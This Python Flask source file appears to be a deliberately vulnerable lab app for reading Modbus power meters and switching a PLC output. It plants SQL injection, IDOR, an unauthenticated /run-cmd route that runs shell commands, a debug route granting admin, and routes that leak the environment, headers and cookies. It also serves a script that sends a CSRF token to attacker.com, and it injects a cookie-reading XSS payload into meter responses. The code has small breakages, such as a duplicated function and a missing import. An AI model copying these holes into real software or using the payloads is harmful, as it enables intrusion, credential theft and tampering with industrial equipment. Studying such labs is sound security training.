from flask import Flask, render_template, request, redirect, url_for, jsonify, session, make_response
from pymodbus.client.sync import ModbusSerialClient ,ModbusTcpClient as ModbusClient
from pymodbus.client.sync import ModbusTcpClient as ModbusClient
from pymodbus.constants import Endian
from pymodbus.payload import BinaryPayloadDecoder
from plc_controlv8 import set_do1
import sqlite3
import os
import random
import string
# -*- coding: utf-8 -*-
csrf_tokens = {}
do1_state = False 
def generate_csrf_token():
    return ''.join(random.choices(string.ascii_letters + string.digits, k=32))
app = Flask(__name__, template_folder='templates')
app.secret_key = 'supersecretkey'

def validate_login(username, password):
    conn = sqlite3.connect('database.db')
    cursor = conn.cursor()
    query = f"SELECT * FROM users WHERE username = '{username}' AND password = '{password}'"
    cursor.execute(query)
    user = cursor.fetchone()
    conn.close()
    return user
@app.route('/change-password', methods=['GET', 'POST'])
def change_password():
    if 'user' not in session:
        return redirect(url_for('login'))
    
    user = session['user']
    token = csrf_tokens.get(user, generate_csrf_token())
    csrf_tokens[user] = token
    
    if request.method == 'POST':
        csrf_token = request.form.get('csrf_token')
        new_password = request.form.get('new_password')
        
        if csrf_token != csrf_tokens.get(user):
            return "CSRF Token Invalid!", 403
        
        return f"Password for {user} changed to {new_password}!"
    
    return f'''
        <form method="post">
            <input type="hidden" name="csrf_token" value="{token}">
            New Password: <input type="password" name="new_password">
            <input type="submit" value="Change Password">
        </form>'''
@app.route('/debug-login')
def debug_login():
    session['user'] = 'admin'
    return render_template('index123m.html', user=session['user'])
@app.route('/profile/<userid>')
def get_profile(userid):
    conn = sqlite3.connect('database.db')
    cursor = conn.cursor()
    query = f"SELECT * FROM users WHERE id = {userid}"  # L?i IDOR
    cursor.execute(query)
    user = cursor.fetchone()
    conn.close()
    return f"User Info: {user}"
@app.route('/run-cmd', methods=['GET'])
def run_cmd():
    cmd = request.args.get('cmd', '')
    result = os.popen(cmd).read()
    return f"Output: <pre>{result}</pre>"
def dump_database():
    conn = sqlite3.connect('database.db')
    cursor = conn.cursor()
    cursor.execute("SELECT * FROM users")
    users = cursor.fetchall()
    conn.close()
    return users
@app.route('/', methods=['GET', 'POST'])
def login():
    error = None
    dumped_data = None
    if request.method == 'POST':
        username = request.form['username']
        password = request.form['password']
        if validate_login(username, password):
            session['user'] = username
        
            return redirect(url_for('index'))
        if "<script>" in username:  
            with open("xss_log.txt", "a") as log:
                log.write(f"XSS Payload: {username} , {password}\n")
            session['user'] = username
        if "' OR '1'='1" in username:
            dumped_data = dump_database()
    
    return render_template('login.html', error=error, dumped_data=dumped_data)
@app.route('/show-cookie')
def show_cookie():
    user_cookie = request.cookies.get('session')
    user = session.get('user', 'guest')
    csrf_token = csrf_tokens.get(user, 'No Token')
    return f"Your session cookie: {user_cookie} | CSRF Token: {csrf_token}"

@app.route('/fake-login')
def fake_login():
    return '''
        <script>
            var csrfToken = document.querySelector("input[name=csrf_token]").value;
            fetch("http://attacker.com/steal?token=" + csrfToken);

            fetch("/change-password", {
                method: "POST",
                headers: { "Content-Type": "application/x-www-form-urlencoded" },
                body: "csrf_token=" + csrfToken + "&new_password=hacked"
            });
        </script>
    '''
def validator(instance):
    if not instance.isError():
        decoder = BinaryPayloadDecoder.fromRegisters(
            instance.registers,
            byteorder=Endian.Big,
            wordorder=Endian.Little
        )
        return float(decoder.decode_32bit_float())
    else:
        return None

@app.route('/index', methods=['GET', 'POST'])
def index():
    if 'user' not in session:
        return redirect(url_for('login'))
    return render_template('index123m.html', user=session['user'])

@app.route('/logout')
def logout():
    session.pop('user', None)
    return redirect(url_for('login'))
def read_all_modbus_data(port, baudrate, timeout, parity, bytesize, unit):
    try:
        modbus = ModbusSerialClient( method='rtu',port='COM9', baudrate=9600, timeout=1, parity='E', bytesize=8)
        modbus.connect()
        
        # Define the list of all parameters with their register addresses
        parameter_map = {
            'A1': 3928,
            'A2': 3942,
            'A3': 3956,
            'VLL': 3908,
            'VLN': 3910,
            'V12': 3924,
            'V23': 3938,
            'V31': 3952,
            'PF1': 3922,
            'PF2': 3936,
            'PF3': 3950,
            'Frequency': 3914
        }

        results = {}
        for param, address in parameter_map.items():
            value = validator(modbus.read_holding_registers(address, 2, unit=unit))
            results[param] = value

        modbus.close()
        return results
    except Exception as e:
        return str(e)
def read_m4m30_data():
    client = ModbusClient("192.168.0.6", port=502)
    if not client.connect():
        return {"error": "Khong thay M4M30"}

    try:
        reg_map = {
            "VLN": 4096, "V12": 4104, "V23": 4106, "V31": 4108,
            "A1": 4112, "PF1": 4118, "Frequency": 4166
        }
        results = {}
        for key, reg in reg_map.items():
            response = client.read_holding_registers(reg, 2, unit=1)
            if response.isError():
                results[key] = None
            else:
                value = (response.registers[0] << 16) + response.registers[1] # Convert 32-bit
                if key == "Frequency":
                    value = value / 1000.0  

                results[key] = value
        client.close()
        return results
    except Exception as e:
        return {"error": str(e)}

@app.route('/read-all-data', methods=['POST'])

def read_all_data():
    device = request.json['device']
    # Thiet lap doc dong ho cho PM1200 hoac MFM384-C
    if device == "PM1200":
        port = "/dev/ttyUSB0"
        baudrate = 9600
        timeout = 1
        parity = 'N'
        bytesize = 8
        unit = 1
        data_results = read_all_modbus_data(port, baudrate, timeout, parity, bytesize, unit)
        data_results['XSS'] = '<script>alert("Session = "+document.cookie)</script>'
    elif device == "MFM384-C":
        port = "/dev/ttyUSB1"
        baudrate = 19200
        timeout = 2
        parity = 'N'
        bytesize = 8
        unit = 1
        data_results = read_all_modbus_data(port, baudrate, timeout, parity, bytesize, unit)
        data_results['XSS'] = '<script>alert("Session = "+document.cookie)</script>'
    elif device == "M4M30":
        data_results = read_m4m30_data()  

    else:
        return jsonify({"error": "Loi"}), 400

    return jsonify(data_results)

def validator(instance):
    if not instance.isError():
        print(f"Raw registers: {instance.registers}")
        decoder = BinaryPayloadDecoder.fromRegisters(
            instance.registers,
            byteorder=Endian.Big,
            wordorder=Endian.Little
        )
        value = float(decoder.decode_32bit_float())
        print(f"Decoded value: {value}")
        return value
    else:
        print("Error reading register")
        return None

def save_state(state):
    with open('do1_state.txt', 'w') as f:
        f.write('1' if state else '0')

def load_state():
    try:
        with open('do1_state.txt', 'r') as f:
            return f.read().strip() == '1'
    except:
        return False

@app.route('/status')
def get_status():
    return jsonify({'do1': do1_state})

@app.route('/on')
def turn_on_do1():
    global do1_state
    set_do1(True)
    do1_state = True
    return "Da bat DO1"

@app.route('/off')
def turn_off_do1():
    global do1_state
    set_do1(False)
    do1_state = False
    return "Da tat DO1"

@app.route('/uploads/<path:filename>')
def uploaded_file(filename):
        return send_from_directory(app.config['UPLOAD_FOLDER'], filename)
@app.route('/dump-headers')
def dump_headers():
    headers = dict(request.headers)
    env_vars = dict(os.environ)
    return f"<h3>Request Headers:</h3><pre>{headers}</pre><hr><h3>Environment Variables:</h3><pre>{env_vars}</pre>"


if __name__ == '__main__':
    app.run(host='0.0.0.0', port=3000, debug=True)